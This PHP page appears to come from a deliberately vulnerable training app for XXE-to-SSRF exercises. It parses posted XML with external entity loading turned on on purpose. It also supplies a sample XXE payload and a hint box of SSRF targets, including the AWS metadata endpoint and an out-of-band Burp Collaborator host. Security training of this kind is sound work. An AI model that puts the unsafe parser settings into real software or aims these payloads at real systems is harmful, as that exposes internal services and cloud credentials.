<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'XXE SSRF';
include '../includes/header.php';
$output='';
if($_SERVER['REQUEST_METHOD']==='POST'){
    $xml_data=$_POST['xml']??'';
    libxml_disable_entity_loader(false);
    ob_start();
    $doc=@simplexml_load_string($xml_data,null,LIBXML_NOENT|LIBXML_DTDLOAD);
    ob_end_clean();
    if($doc) $output=print_r($doc,true); else $output="Parse error - but entity might have been fetched!";
    siem_log($conn,'CRITICAL','XXE_SSRF',"XXE SSRF attempt",$xml_data);
}
?>
<div class="container">
<div class="page-title">📄 XXE — SSRF via XML External Entity</div>
<div class="page-desc">ID: xxe-02 | CRITICAL — XXE to reach internal services</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">📋 XML Parser</div>
  <form method="POST">
    <div class="form-group"><label>XML Payload</label>
    <textarea name="xml" rows="10" style="font-family:monospace;font-size:12px;"><?php echo htmlspecialchars($_POST['xml']??'<?xml version="1.0"?>
<!DOCTYPE test [
  <!ENTITY xxe SYSTEM "http://127.0.0.1:80/">
]>
<data>&xxe;</data>'); ?></textarea></div>
    <button type="submit" class="btn btn-danger">Parse & Fetch</button>
  </form>
</div>
<div class="card">
  <div class="card-title">Result + Hints</div>
  <?php if($output): ?><div class="terminal"><?php echo htmlspecialchars($output); ?></div><?php endif; ?>
  <div class="hint-box hint-danger" style="margin-top:10px;"><div class="hint-title">⚡ XXE→SSRF Payloads</div>
  Internal HTTP: <code>http://127.0.0.1:80/</code><br>
  MySQL: <code>http://127.0.0.1:3306/</code><br>
  AWS: <code>http://169.254.169.254/latest/meta-data/</code><br>
  OOB: <code>http://YOUR.burpcollaborator.net/</code>
  </div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
